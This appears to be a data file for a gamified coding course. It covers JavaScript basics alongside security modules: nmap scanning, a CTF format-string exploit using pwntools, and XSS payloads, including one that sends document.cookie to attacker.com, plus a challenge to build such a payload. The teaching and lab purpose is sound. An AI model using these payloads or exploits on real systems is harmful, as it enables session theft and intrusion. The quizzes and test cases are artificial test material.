    codeExample: "import subprocess\nimport json\nimport xml.etree.ElementTree as ET\n\ndef nmap_scan(target: str, ports: str = '1-1000') -> list[dict]:\n    result = subprocess.run(\n        ['nmap', '-sV', '-oX', '-', '-p', ports, target],\n        capture_output=True, text=True, timeout=120\n    )\n    root = ET.fromstring(result.stdout)\n    services = []\n    for port in root.iter('port'):\n        service = port.find('service')\n        services.append({\n            'port': int(port.get('portid', 0)),\n            'state': port.find('state').get('state', 'unknown'),\n            'service': service.get('name', 'unknown') if service is not None else 'unknown',\n            'version': service.get('version', '') if service is not None else '',\n        })\n    return services\n\nopen_ports = nmap_scan('192.168.1.100')\nfor svc in open_ports:\n    if svc['state'] == 'open':\n        print(f\"Port {svc['port']}: {svc['service']} {svc['version']}\")",
    codeLanguage: "python",
    quiz: {
    question: "How does Vibe's security agent chain multiple tools together in a workflow?",
    options: ["By importing tools directly as Python modules", "By running tools via subprocess and parsing structured output", "By using a shared database", "By sending HTTP requests between tools"],
    correct: 1,
    explanation: "Vibe's agent loop chains tools by running them via bash/subprocess, capturing structured output, and feeding parsed results to the next step.",
  },
    challenge: {
    description: "Write a function that runs gobuster directory scan and returns a list of discovered paths.",
    starterCode: "import subprocess\n\ndef gobuster_scan(target_url: str, wordlist: str) -> list[str]:\n    # TODO: Run gobuster dir with the target and wordlist\n    # TODO: Parse stdout for discovered paths\n    # TODO: Return list of found URLs\n    pass",
    language: "python",
    hints: ["Use subprocess.run with ['gobuster', 'dir', '-u', target_url, '-w', wordlist, '-q']", "Split stdout by lines and filter for paths that start with /", "Add a timeout parameter to prevent hanging on large scans"],
    xpReward: 120,
  },
    xpReward: 60,
  },
  {
    id: "py-m2-l3",
    title: "CTF Solve Scripts",
    theory: "Vibe's ChallengeSystem provides CTF challenges with source code, Makefiles, and solve templates. Writing automated solve scripts is the core skill. The pattern: analyze the binary with Vibe's decompiler, identify the vulnerability, write a pwntools script, and submit the flag. Vibe's gameStore awards XP when flags are correct. Your solve scripts should be deterministic and handle edge cases like ASLR.",
    codeExample: "from pwn import *\n\ncontext.binary = './fmt_leak'\ncontext.log_level = 'warn'\n\ndef solve():\n    p = process(context.binary)\n    \n    # Leak stack canary using format string\n    p.sendline(b'%17$p')\n    canary = int(p.recvline().strip(), 16)\n    log.success(f'Canary: {hex(canary)}')\n    \n    # Leak return address\n    p.sendline(b'%19$p')\n    ret_addr = int(p.recvline().strip(), 16)\n    base = ret_addr - 0x1234  # offset from decompiler\n    log.success(f'Base: {hex(base)}')\n    \n    # Build payload preserving canary\n    win = base + 0x401196\n    payload = flat(b'A' * 64, canary, b'B' * 8, win)\n    p.sendline(payload)\n    \n    flag = p.recvall(timeout=2)\n    print(flag.decode())\n\nsolve()",
    codeLanguage: "python",
    quiz: {
    question: "What does Vibe's ChallengeSystem award when you submit a correct flag?",
    options: ["Gems only", "XP via gameStore.addXP()", "A new agent unlock", "Nothing - it just marks it solved"],
    correct: 1,
    explanation: "Vibe's ChallengeSystem calls gameStore.addXP() with the challenge's xpReward when a correct flag is submitted.",
  },
    challenge: {
    description: "Write a solve script for a format string vulnerability that leaks a stack value at offset %7$p.",
    starterCode: "from pwn import *\n\ndef solve_fmt():\n    p = process('./fmt_leak')\n    # TODO: Send format string to leak stack value at offset 7\n    # TODO: Parse the leaked hex value\n    # TODO: Print the leaked address\n    pass\n\nsolve_fmt()",
    language: "python",
    hints: ["Send b'%7$p' as input to trigger the format string vulnerability", "Use p.recvline() and int(value, 16) to parse the hex output", "Remember to handle the b'' byte prefix when parsing the response"],
    xpReward: 120,
  },
    xpReward: 60,
  },
  ],
},
  ],
},

{
  id: "javascript",
  language: "JavaScript",
  icon: "\ud83d\udfe8",
  color: "#F7DF1E",
  description: "JavaScript for web vulnerability demos and payload crafting within Vibe.",
  vibeContext: "JS powers XSS payloads for Vibe's HOG Probes panel, DOM injection demos for the security scanner, and browser verification scripts.",
  modules: [
  {
  id: "js-m0",
  title: "JavaScript Fundamentals",
  description: "Core JS skills with automated test grading.",
  lessons: [
  {
    id: "js-m0-l1",
    title: "String Processing & Output",
    theory: "Node.js reads stdin and writes to stdout just like Python, but the API is callback-based. For competitive-style problems, `process.stdin` collects input and `console.log()` writes output. The pattern: read all input, split into lines, process, print results. String methods like `.trim()`, `.split()`, `.toUpperCase()`, and template literals make text manipulation concise.",
    codeExample: "// Read all stdin, process, write to stdout\nconst lines = require('fs').readFileSync('/dev/stdin', 'utf8').trim().split('\\n');\nconst name = lines[0];\nconsole.log(`Hello, ${name}!`);\n\n// String manipulation\nconst reversed = name.split('').reverse().join('');\nconsole.log(reversed);",
    codeLanguage: "javascript",
    quiz: {
      question: "What does 'hello'.split('').reverse().join('') return?",
      options: ["'hello'", "'olleh'", "['o','l','l','e','h']", "undefined"],
      correct: 1,
      explanation: "split('') converts to array of chars, reverse() reverses in place, join('') concatenates back to string: 'olleh'.",
    },
    challenge: {
      description: "Read a single line from stdin. Print it reversed on the first line, then print its length on the second line.",
      starterCode: "const input = require('fs').readFileSync('/dev/stdin', 'utf8').trim();\n// TODO: print reversed string\n// TODO: print length",
      language: "javascript",
      hints: ["Use .split('').reverse().join('') to reverse", "Use .length for string length", "console.log() adds a newline automatically"],
      xpReward: 80,
      testCases: [
        { name: "Basic reversal", input: "hello", expectedOutput: "olleh\n5" },
        { name: "Single char", input: "x", expectedOutput: "x\n1" },
        { name: "Palindrome", input: "racecar", expectedOutput: "racecar\n7" },
      ],
    },
    xpReward: 40,
  },
  {
    id: "js-m0-l2",
    title: "Array Methods & Reduce",
    theory: "JavaScript arrays have powerful built-in methods: `map()` transforms each element, `filter()` selects elements matching a condition, and `reduce()` accumulates a single result. These are the functional programming workhorses of JS — Vibe's renderer uses them extensively in stores and components. Chaining them together like `arr.filter(x => x > 0).map(x => x * 2).reduce((a, b) => a + b, 0)` is idiomatic.",
    codeExample: "const nums = [1, 2, 3, 4, 5];\n\n// map + filter + reduce chain\nconst result = nums\n  .filter(n => n % 2 !== 0)   // [1, 3, 5]\n  .map(n => n * n)             // [1, 9, 25]\n  .reduce((sum, n) => sum + n, 0); // 35\n\nconsole.log(result);",
    codeLanguage: "javascript",
    quiz: {
      question: "What does [1,2,3].reduce((a, b) => a + b, 0) return?",
      options: ["[1, 2, 3]", "6", "0", "'123'"],
      correct: 1,
      explanation: "reduce accumulates: 0+1=1, 1+2=3, 3+3=6. The initial value 0 is the starting accumulator.",
    },
    challenge: {
      description: "Read a line of space-separated integers. Print the sum of all even numbers, then the sum of all odd numbers, each on its own line.",
      starterCode: "const nums = require('fs').readFileSync('/dev/stdin', 'utf8').trim().split(' ').map(Number);\n// TODO: sum evens\n// TODO: sum odds\n// TODO: print both",
      language: "javascript",
      hints: ["Use .filter(n => n % 2 === 0) for evens", "Use .reduce((a, b) => a + b, 0) for sum", "Print even sum first, then odd sum"],
      xpReward: 80,
      testCases: [
        { name: "Mixed numbers", input: "1 2 3 4 5 6", expectedOutput: "12\n9" },
        { name: "All even", input: "2 4 6", expectedOutput: "12\n0" },
        { name: "All odd", input: "1 3 5", expectedOutput: "0\n9" },
      ],
    },
    xpReward: 40,
  },
  {
    id: "js-m0-l3",
    title: "Objects & Map/Set",
    theory: "JavaScript objects are key-value stores, similar to Python dictionaries. For frequency counting, you can use a plain object or the `Map` class. `Set` stores unique values — perfect for deduplication. In Vibe's codebase, objects model everything from tool registries to agent configurations. The spread operator `{...obj, key: value}` creates immutable updates, which is how Zustand stores work.",
    codeExample: "// Frequency counting with object\nconst words = 'the cat sat on the mat'.split(' ');\nconst freq = {};\nfor (const w of words) {\n  freq[w] = (freq[w] || 0) + 1;\n}\nconsole.log(freq); // { the: 2, cat: 1, sat: 1, on: 1, mat: 1 }\n\n// Set for unique values\nconst unique = [...new Set(words)];\nconsole.log(unique.length); // 5",
    codeLanguage: "javascript",
    quiz: {
      question: "What does new Set([1, 2, 2, 3, 3, 3]).size return?",
      options: ["6", "3", "[1, 2, 3]", "undefined"],
      correct: 1,
      explanation: "Set stores only unique values. [1, 2, 2, 3, 3, 3] has 3 unique values, so size is 3.",
    },
    challenge: {
      description: "Read a line of space-separated words. Print the number of unique words on the first line, then print each unique word (in order of first appearance) on subsequent lines.",
      starterCode: "const words = require('fs').readFileSync('/dev/stdin', 'utf8').trim().split(' ');\n// TODO: find unique words preserving order\n// TODO: print count then each word",
      language: "javascript",
      hints: ["[...new Set(words)] preserves insertion order and deduplicates", "Print the .length first, then iterate and console.log each", "Set maintains insertion order in JS"],
      xpReward: 80,
      testCases: [
        { name: "With duplicates", input: "the cat sat on the mat", expectedOutput: "5\nthe\ncat\nsat\non\nmat" },
        { name: "All unique", input: "a b c", expectedOutput: "3\na\nb\nc" },
        { name: "All same", input: "x x x x", expectedOutput: "1\nx" },
      ],
    },
    xpReward: 40,
  },
  ],
},
  {
  id: "js-m0b",
  title: "Functions & Scope",
  description: "Function types, closures, callbacks, and async patterns — the core of JavaScript's execution model.",
  lessons: [
  {
    id: "js-m0b-l1",
    title: "Functions: Declarations, Expressions & Arrows",
    theory: "JavaScript has three function forms. Declarations (`function add(a, b) { ... }`) are hoisted — you can call them before their definition. Expressions (`const add = function(a, b) { ... }`) are not hoisted and behave like any other variable assignment. Arrow functions (`const add = (a, b) => a + b`) are concise and do not bind their own `this`, making them ideal for callbacks. Each form has trade-offs: use declarations for top-level named functions, arrows for inline callbacks.",
    codeExample: "// Declaration — hoisted\nfunction greet(name) {\n  return `Hello, ${name}!`;\n}\n\n// Expression — not hoisted\nconst square = function(x) {\n  return x * x;\n};\n\n// Arrow — concise, no own `this`\nconst double = (x) => x * 2;\n\n// Arrow with body\nconst clamp = (val, min, max) => {\n  if (val < min) return min;\n  if (val > max) return max;\n  return val;\n};\n\nconsole.log(greet('Vibe'));  // Hello, Vibe!\nconsole.log(square(5));       // 25\nconsole.log(double(7));       // 14\nconsole.log(clamp(15, 0, 10)); // 10",
    codeLanguage: "javascript",
    quiz: {
      question: "Which function form is hoisted in JavaScript?",
      options: ["Arrow functions", "Function expressions", "Function declarations", "All three are hoisted"],
      correct: 2,
      explanation: "Only function declarations are hoisted. Expressions and arrows are assigned to variables, which are not available until the assignment line executes.",
    },
    challenge: {
      description: "Read a line of space-separated integers. Write an arrow function `maxOf` that returns the largest value. Print the result.",
      starterCode: "const nums = require('fs').readFileSync('/dev/stdin', 'utf8').trim().split(' ').map(Number);\n// TODO: define maxOf as an arrow function\n// TODO: print the result",
      language: "javascript",
      hints: ["Use Math.max(...nums) inside the arrow function", "Arrow syntax: const maxOf = (arr) => ...", "Print with console.log"],
      xpReward: 25,
      testCases: [
        { name: "Mixed values", input: "3 7 2 9 1", expectedOutput: "9" },
        { name: "Single value", input: "42", expectedOutput: "42" },
        { name: "Negative values", input: "-5 -1 -10", expectedOutput: "-1" },
      ],
    },
    xpReward: 25,
  },
  {
    id: "js-m0b-l2",
    title: "Closures & Lexical Scope",
    theory: "A closure is a function that remembers variables from the scope where it was created, even after that scope has exited. This happens because JavaScript uses lexical scoping — functions look up variables based on where they were defined, not where they are called. Closures are the mechanism behind private state, factory functions, and most callback patterns in Node.js and the browser.",
    codeExample: "// Closure: counter remembers `count`\nfunction makeCounter() {\n  let count = 0;\n  return {\n    increment: () => ++count,\n    get: () => count,\n  };\n}\n\nconst c = makeCounter();\nc.increment();\nc.increment();\nconsole.log(c.get()); // 2\n\n// Factory using closure\nfunction multiplier(factor) {\n  return (x) => x * factor;\n}\n\nconst triple = multiplier(3);\nconsole.log(triple(5)); // 15",
    codeLanguage: "javascript",
    quiz: {
      question: "What does a closure capture?",
      options: ["Global variables only", "Variables from the enclosing lexical scope", "Copies of all variables at call time", "Nothing — JS has no closures"],
      correct: 1,
      explanation: "A closure captures references to variables from its enclosing lexical scope, and those references remain live even after the outer function returns.",
    },
    challenge: {
      description: "Read two lines: a multiplier factor on line 1, and space-separated integers on line 2. Write a `makeMultiplier(factor)` closure factory. Apply the returned function to each integer and print the results space-separated.",
      starterCode: "const lines = require('fs').readFileSync('/dev/stdin', 'utf8').trim().split('\\n');\nconst factor = parseInt(lines[0], 10);\nconst nums = lines[1].split(' ').map(Number);\n// TODO: makeMultiplier closure factory\n// TODO: apply to each num and print space-separated",
      language: "javascript",
      hints: ["makeMultiplier returns (x) => x * factor", "Use nums.map(fn).join(' ') to apply and format", "The closure captures `factor` from the outer scope"],
      xpReward: 30,
      testCases: [
        { name: "Triple", input: "3\n1 2 3 4", expectedOutput: "3 6 9 12" },
        { name: "Double", input: "2\n5 10", expectedOutput: "10 20" },
        { name: "Identity", input: "1\n7 8 9", expectedOutput: "7 8 9" },
      ],
    },
    xpReward: 30,
  },
  {
    id: "js-m0b-l3",
    title: "Callbacks & Higher-Order Functions",
    theory: "A higher-order function either takes a function as an argument or returns one. This is the backbone of JavaScript — `Array.map()`, `Array.filter()`, `setTimeout`, and event listeners all accept callbacks. The callback pattern passes control: 'when you are done, call this function with the result.' Understanding this pattern is essential because Node.js I/O, Vibe's IPC handlers, and browser events all use it.",
    codeExample: "// Higher-order: function that takes a function\nfunction applyTwice(fn, value) {\n  return fn(fn(value));\n}\n\nconst addThree = (x) => x + 3;\nconsole.log(applyTwice(addThree, 7)); // 13\n\n// Custom filter implementation\nfunction myFilter(arr, predicate) {\n  const result = [];\n  for (const item of arr) {\n    if (predicate(item)) result.push(item);\n  }\n  return result;\n}\n\nconst evens = myFilter([1, 2, 3, 4, 5, 6], (n) => n % 2 === 0);\nconsole.log(evens); // [2, 4, 6]",
    codeLanguage: "javascript",
    quiz: {
      question: "Which of these is a higher-order function?",
      options: ["Math.sqrt", "console.log", "Array.prototype.map", "parseInt"],
      correct: 2,
      explanation: "Array.prototype.map takes a callback function as an argument and applies it to each element, making it a higher-order function.",
    },
    challenge: {
      description: "Read a line of space-separated integers. Write a function `applyAndSum(arr, fn)` that applies `fn` to each element and returns the sum. Use it with a squaring function to print the sum of squares.",
      starterCode: "const nums = require('fs').readFileSync('/dev/stdin', 'utf8').trim().split(' ').map(Number);\n// TODO: define applyAndSum(arr, fn)\n// TODO: define a squaring function\n// TODO: print the sum of squares",
      language: "javascript",
      hints: ["applyAndSum can use arr.map(fn).reduce((a, b) => a + b, 0)", "Squaring: (x) => x * x", "Print the single result with console.log"],
      xpReward: 30,
      testCases: [
        { name: "Basic squares", input: "1 2 3", expectedOutput: "14" },
        { name: "Single value", input: "5", expectedOutput: "25" },
        { name: "With zero", input: "0 4 3", expectedOutput: "25" },
      ],
    },
    xpReward: 30,
  },
  {
    id: "js-m0b-l4",
    title: "Promises & async/await",
    theory: "Promises represent values that will arrive in the future. A Promise is in one of three states: pending, fulfilled, or rejected. `.then()` chains transformations; `.catch()` handles errors. `async/await` is syntactic sugar over Promises — `await` pauses execution until the Promise resolves, making asynchronous code read like synchronous code. Vibe's entire IPC layer and all provider API calls use async/await for non-blocking streaming.",
    codeExample: "// Promise basics\nfunction delay(ms) {\n  return new Promise((resolve) => setTimeout(resolve, ms));\n}\n\n// async/await usage\nasync function fetchData(url) {\n  try {\n    const response = await fetch(url);\n    const data = await response.json();\n    return data;\n  } catch (err) {\n    console.error('Failed:', err.message);\n    return null;\n  }\n}\n\n// Promise.all for parallel work\nasync function fetchMany(urls) {\n  const results = await Promise.all(urls.map((u) => fetch(u)));\n  return results;\n}",
    codeLanguage: "javascript",
    quiz: {
      question: "What does `await` do inside an async function?",
      options: ["Blocks the entire Node.js event loop", "Pauses the function until the Promise resolves, yielding to the event loop", "Converts a Promise to a callback", "Throws an error if the Promise rejects"],
      correct: 1,
      explanation: "await pauses only the async function's execution and yields control back to the event loop. Other code continues running while the Promise is pending.",
    },
    challenge: {
      description: "Read a single integer N from stdin. Write an async function `countdown(n)` that returns a Promise resolving to the string 'done' after printing numbers from N down to 1 (each on its own line). Call it and print the resolved value.",
      starterCode: "const n = parseInt(require('fs').readFileSync('/dev/stdin', 'utf8').trim(), 10);\n// TODO: async function countdown(n)\n// TODO: print n down to 1, then resolve 'done'\n// TODO: call it and print the resolved value",
      language: "javascript",
      hints: ["Use a for loop inside the async function to print numbers", "Return 'done' at the end of the function", "Use .then(val => console.log(val)) or await the call"],
      xpReward: 30,
      testCases: [
        { name: "Count from 3", input: "3", expectedOutput: "3\n2\n1\ndone" },
        { name: "Count from 1", input: "1", expectedOutput: "1\ndone" },
        { name: "Count from 5", input: "5", expectedOutput: "5\n4\n3\n2\n1\ndone" },
      ],
    },
    xpReward: 30,
  },
  ],
},
  {
  id: "js-m0c",
  title: "Objects & Modern JS",
  description: "Object patterns, destructuring, classes, and ES6 modules — writing idiomatic modern JavaScript.",
  lessons: [
  {
    id: "js-m0c-l1",
    title: "Objects: Creation, Properties & Methods",
    theory: "Objects are JavaScript's fundamental data type — almost everything is an object. Object literals `{}` create key-value stores. Properties are accessed with dot notation (`obj.key`) or bracket notation (`obj['key']`). Methods are properties whose values are functions. `Object.keys()`, `Object.values()`, and `Object.entries()` convert objects to iterable arrays. The `in` operator checks for property existence.",
    codeExample: "const tool = {\n  name: 'bash',\n  canExecute: true,\n  permissions: ['read', 'write', 'execute'],\n  run(cmd) {\n    return `Running: ${cmd}`;\n  },\n};\n\nconsole.log(tool.name);           // 'bash'\nconsole.log(tool['canExecute']);   // true\nconsole.log(tool.run('ls -la'));   // 'Running: ls -la'\n\n// Iteration\nfor (const [key, val] of Object.entries(tool)) {\n  if (typeof val !== 'function') {\n    console.log(`${key}: ${val}`);\n  }\n}",
    codeLanguage: "javascript",
    quiz: {
      question: "What does Object.keys({a: 1, b: 2, c: 3}) return?",
      options: ["[1, 2, 3]", "['a', 'b', 'c']", "[['a', 1], ['b', 2], ['c', 3]]", "3"],
      correct: 1,
      explanation: "Object.keys() returns an array of the object's own enumerable property names (keys), not values.",
    },
    challenge: {
      description: "Read a line of 'key:value' pairs separated by spaces (e.g. 'a:1 b:2 c:3'). Build an object from them and print each key-value pair on its own line sorted by key, in the format 'key=value'.",
      starterCode: "const input = require('fs').readFileSync('/dev/stdin', 'utf8').trim();\n// TODO: parse pairs into an object\n// TODO: sort by key and print 'key=value'",
      language: "javascript",
      hints: ["Split by space, then split each pair by ':'", "Use Object.fromEntries or a for loop to build the object", "Sort with Object.keys(obj).sort() then iterate"],
      xpReward: 25,
      testCases: [
        { name: "Three pairs", input: "c:3 a:1 b:2", expectedOutput: "a=1\nb=2\nc=3" },
        { name: "Single pair", input: "x:42", expectedOutput: "x=42" },
        { name: "Alphabetical input", input: "name:vibe version:1", expectedOutput: "name=vibe\nversion=1" },
      ],
    },
    xpReward: 25,
  },
  {
    id: "js-m0c-l2",
    title: "Destructuring & Spread",
    theory: "Destructuring extracts values from arrays or properties from objects into distinct variables in a single statement. Array destructuring uses position: `const [a, b] = [1, 2]`. Object destructuring uses property names: `const {name, age} = person`. The spread operator (`...`) expands iterables into individual elements — use it to clone arrays, merge objects, or collect remaining arguments into a rest parameter.",
    codeExample: "// Object destructuring\nconst config = { host: 'localhost', port: 11434, model: 'qwen3' };\nconst { host, port, model } = config;\nconsole.log(`${host}:${port}/${model}`);\n\n// Array destructuring with rest\nconst [first, second, ...rest] = [10, 20, 30, 40, 50];\nconsole.log(first, second); // 10 20\nconsole.log(rest);          // [30, 40, 50]\n\n// Spread: clone and merge\nconst defaults = { theme: 'dark', fontSize: 14 };\nconst userPrefs = { fontSize: 16, language: 'en' };\nconst merged = { ...defaults, ...userPrefs };\nconsole.log(merged); // { theme: 'dark', fontSize: 16, language: 'en' }",
    codeLanguage: "javascript",
    quiz: {
      question: "What does `const {x, ...rest} = {x: 1, y: 2, z: 3}` assign to `rest`?",
      options: ["{x: 1}", "{y: 2, z: 3}", "[2, 3]", "undefined"],
      correct: 1,
      explanation: "The rest pattern `...rest` collects all remaining own enumerable properties not explicitly destructured. x is extracted, so rest gets {y: 2, z: 3}.",
    },
    challenge: {
      description: "Read a JSON object on one line (e.g. '{\"a\":1,\"b\":2,\"c\":3}'). Destructure the first key alphabetically into a variable, collect the rest with spread. Print '<key>=<value>' for the first, then 'rest=<count>' for how many remain.",
      starterCode: "const obj = JSON.parse(require('fs').readFileSync('/dev/stdin', 'utf8').trim());\n// TODO: get sorted keys\n// TODO: destructure first key, count the rest\n// TODO: print results",
      language: "javascript",
      hints: ["Sort Object.keys(obj) to find the first alphabetically", "Use the first key to access obj[firstKey]", "Rest count is Object.keys(obj).length - 1"],
      xpReward: 30,
      testCases: [
        { name: "Three keys", input: "{\"c\":3,\"a\":1,\"b\":2}", expectedOutput: "a=1\nrest=2" },
        { name: "Single key", input: "{\"z\":99}", expectedOutput: "z=99\nrest=0" },
        { name: "Two keys", input: "{\"name\":\"vibe\",\"id\":7}", expectedOutput: "id=7\nrest=1" },
      ],
    },
    xpReward: 30,
  },
  {
    id: "js-m0c-l3",
    title: "Classes & Prototypal Inheritance",
    theory: "ES6 classes are syntactic sugar over JavaScript's prototype-based inheritance. `class` declares a constructor and methods; `extends` creates a subclass. Under the hood, methods live on the prototype object shared by all instances. `super()` calls the parent constructor, and `super.method()` calls parent methods. Unlike classical inheritance, JS objects can also inherit directly via `Object.create()`. Vibe's codebase uses classes for Electron BrowserWindow management and tool definitions.",
    codeExample: "class Tool {\n  constructor(name, permissions) {\n    this.name = name;\n    this.permissions = permissions;\n  }\n\n  canDo(action) {\n    return this.permissions.includes(action);\n  }\n\n  describe() {\n    return `${this.name} [${this.permissions.join(', ')}]`;\n  }\n}\n\nclass ReadTool extends Tool {\n  constructor() {\n    super('read', ['read']);\n  }\n\n  execute(path) {\n    return `Reading ${path}`;\n  }\n}\n\nconst r = new ReadTool();\nconsole.log(r.describe());    // read [read]\nconsole.log(r.canDo('read')); // true\nconsole.log(r.canDo('write')); // false",
    codeLanguage: "javascript",
    quiz: {
      question: "What does `extends` do in a class declaration?",
      options: ["Copies all methods into the new class", "Sets up prototypal inheritance so the child inherits from the parent", "Merges two classes into one", "Creates a mixin"],
      correct: 1,
      explanation: "extends sets the child class's prototype to an object created from the parent's prototype, establishing the prototype chain for inheritance.",
    },
    challenge: {
      description: "Read a line with a shape type and value: 'circle <radius>' or 'rect <width> <height>'. Define a Shape base class and Circle/Rect subclasses with an area() method. Print the area rounded to 2 decimal places. Use 3.14159 for pi.",
      starterCode: "const parts = require('fs').readFileSync('/dev/stdin', 'utf8').trim().split(' ');\n// TODO: class Shape with area() that throws\n// TODO: class Circle extends Shape\n// TODO: class Rect extends Shape\n// TODO: create shape, print area rounded to 2 decimals",
      language: "javascript",
      hints: ["Circle area: 3.14159 * r * r, Rect area: w * h", "Use parseFloat for dimensions", "Use .toFixed(2) for rounding — but note it returns a string, which is fine for printing"],
      xpReward: 30,
      testCases: [
        { name: "Circle", input: "circle 5", expectedOutput: "78.54" },
        { name: "Rectangle", input: "rect 4 6", expectedOutput: "24.00" },
        { name: "Small circle", input: "circle 1", expectedOutput: "3.14" },
      ],
    },
    xpReward: 30,
  },
  {
    id: "js-m0c-l4",
    title: "Modules: import/export & ES6 Patterns",
    theory: "ES6 modules split code into files that export and import values. Named exports (`export function foo()`) let a module expose multiple values; default exports (`export default class`) expose one primary value. Imports use `import { foo } from './mod'` (named) or `import Foo from './mod'` (default). Node.js supports modules via `\"type\": \"module\"` in package.json or `.mjs` extension. Vibe's entire codebase uses ES6 imports — every store, component, and tool is a module.",
    codeExample: "// math.mjs — Named exports\nexport function add(a, b) { return a + b; }\nexport function multiply(a, b) { return a * b; }\nexport const PI = 3.14159;\n\n// app.mjs — Named imports\nimport { add, multiply, PI } from './math.mjs';\nconsole.log(add(2, 3));       // 5\nconsole.log(multiply(4, PI)); // 12.56636\n\n// Re-export pattern (barrel file)\n// index.mjs\nexport { add, multiply } from './math.mjs';\nexport { format } from './format.mjs';\n\n// Default export\nexport default class Logger {\n  log(msg) { console.log(`[LOG] ${msg}`); }\n}",
    codeLanguage: "javascript",
    quiz: {
      question: "What is the difference between a named export and a default export?",
      options: ["There is no difference", "Named exports use curly braces on import; default exports do not", "Default exports are faster", "Named exports can only export functions"],
      correct: 1,
      explanation: "Named exports are imported with curly braces: import { foo }. Default exports are imported without braces: import Foo. A module can have one default and many named exports.",
    },
    challenge: {
      description: "Read lines of 'command args' from stdin. Simulate a module system: if command is 'add', sum the remaining numbers; if 'mul', multiply them; if 'max', find the maximum. Print the result of each command on its own line.",
      starterCode: "const lines = require('fs').readFileSync('/dev/stdin', 'utf8').trim().split('\\n');\n// TODO: define add, mul, max functions\n// TODO: dispatch each line to the right function\n// TODO: print each result",
      language: "javascript",
      hints: ["Split each line: first element is command, rest are numbers", "Use reduce for add and mul, Math.max with spread for max", "Map Number over the args after splitting"],
      xpReward: 35,
      testCases: [
        { name: "Mixed commands", input: "add 1 2 3\nmul 2 3 4\nmax 5 1 9 3", expectedOutput: "6\n24\n9" },
        { name: "Single values", input: "add 7\nmul 5", expectedOutput: "7\n5" },
        { name: "Negative numbers", input: "max -3 -1 -7\nadd -2 5", expectedOutput: "-1\n3" },
      ],
    },
    xpReward: 30,
  },
  ],
},
  {
  id: "js-m1",
  title: "Web Vulnerability Demos",
  description: "Craft web exploits that Vibe's security tools detect and analyze.",
  lessons: [
  {
    id: "js-m1-l1",
    title: "XSS Payloads for HOG Probes",
    theory: "Vibe's HOG Security suite includes a Red Team Probes panel with 154+ AI offensive payloads. Understanding XSS payload construction helps you use and extend this library. The key payload types: reflected XSS (injected via URL params), stored XSS (persisted in databases), and DOM-based XSS (manipulating client-side JS). Vibe's probes panel categorizes these by severity and target model. Writing custom payloads lets you test applications Vibe's browser tools verify.",
    codeExample: "// Reflected XSS payload for Vibe's Probes panel testing\nconst payloads = {\n  basic: '<script>alert(document.cookie)</script>',\n  imgError: '<img src=x onerror=\"fetch(`http://attacker.com/?c=${document.cookie}\")\">' ,\n  svgOnload: '<svg onload=\"eval(atob(\\'YWxlcnQoMSk=\\'))\">',\n  eventHandler: '<div onmouseover=\"alert(1)\">hover me</div>',\n  polyglot: 'javascript:/*--></title></style></textarea></script><svg onload=alert(1)//>',\n};\n\n// Test each payload against a target endpoint\nasync function testPayloads(targetUrl) {\n  for (const [name, payload] of Object.entries(payloads)) {\n    const url = `${targetUrl}?q=${encodeURIComponent(payload)}`;\n    const res = await fetch(url);\n    const body = await res.text();\n    const reflected = body.includes(payload);\n    console.log(`${name}: ${reflected ? 'REFLECTED' : 'filtered'}`);\n  }\n}\n\ntestPayloads('http://localhost:3000/search');",
    codeLanguage: "javascript",
    quiz: {
    question: "How many offensive payloads does Vibe's Red Team Probes panel include?",
    options: ["50+", "100+", "154+", "200+"],
    correct: 2,
    explanation: "Vibe's HOG Security Red Team Probes panel contains 154+ specialized AI offensive payloads including jailbreaks, prompt injection, and data poisoning.",
  },
    challenge: {
    description: "Write a function that generates an XSS payload using an img tag with an onerror handler that exfiltrates cookies to a callback URL.",
    starterCode: "function generateXSSPayload(callbackUrl) {\n  // TODO: Create an <img> tag with invalid src\n  // TODO: Add onerror that fetches callbackUrl with document.cookie\n  // TODO: Return the complete payload string\n}",
    language: "javascript",
    hints: ["Use <img src=x onerror=\"...\"> as the base", "The onerror should call fetch() with the callback URL and document.cookie as a query parameter", "Use template literals and encodeURIComponent for the cookie value"],
    xpReward: 100,
  },
    xpReward: 50,
  },
  {
    id: "js-m1-l2",
    title: "DOM Injection Patterns",
    theory: "Vibe's security scanner detects DOM-based XSS where user input flows into dangerous sinks like `innerHTML`, `document.write()`, or `eval()`. Understanding these patterns helps you write vulnerable demos for testing and recognize when Vibe flags code. The key sources: `location.hash`, `location.search`, `document.referrer`, `postMessage`. The sinks: `innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout(string)`. Vibe's attack path engine maps these source-to-sink flows.",
    codeExample: "// DOM XSS: source -> sink flow that Vibe's scanner detects\n\n// VULNERABLE: location.hash flows into innerHTML\nfunction renderSearch() {\n  const query = decodeURIComponent(location.hash.slice(1));\n  document.getElementById('results').innerHTML = `Results for: ${query}`;\n}\n\n// VULNERABLE: postMessage without origin check\nwindow.addEventListener('message', (event) => {\n  // No origin validation!\n  document.getElementById('widget').innerHTML = event.data;\n});\n\n// SAFE: Using textContent instead of innerHTML\nfunction renderSearchSafe() {\n  const query = decodeURIComponent(location.hash.slice(1));\n  document.getElementById('results').textContent = `Results for: ${query}`;\n}\n\n// SAFE: postMessage with origin check\nwindow.addEventListener('message', (event) => {\n  if (event.origin !== 'https://trusted.com') return;\n  document.getElementById('widget').textContent = event.data;\n});",
    codeLanguage: "javascript",
    quiz: {
    question: "Which JavaScript property is a SAFE alternative to innerHTML for preventing DOM XSS?",
    options: ["outerHTML", "document.write", "textContent", "eval"],
    correct: 2,
    explanation: "textContent renders text without parsing HTML, preventing DOM-based XSS. innerHTML parses the string as HTML, executing any embedded scripts.",
  },
    challenge: {
    description: "Write a function that takes user input and demonstrates both a vulnerable (innerHTML) and safe (textContent) rendering approach.",
    starterCode: "function renderUserInput(input, elementId) {\n  // TODO: Get the element by ID\n  // TODO: Show the VULNERABLE way (innerHTML)\n  // TODO: Show the SAFE way (textContent)\n  // TODO: Return which method was used\n}",
    language: "javascript",
    hints: ["Use document.getElementById(elementId) to get the target element", "innerHTML = input is vulnerable, textContent = input is safe", "Return an object with both rendered outputs for comparison"],
    xpReward: 100,
  },
    xpReward: 50,
  },
  {
    id: "js-m1-l3",
    title: "Browser Verification Scripts",
    theory: "Vibe's browser verification tool uses Puppeteer to navigate pages, take screenshots, click elements, and type into forms. Writing test scripts that this tool can execute lets you verify web application security. The pattern: navigate to a target, inject a payload, check if it executed. Vibe's `browser_navigate`, `browser_screenshot`, and `browser_inspect` tools automate this. Your scripts should output structured results Vibe can parse.",
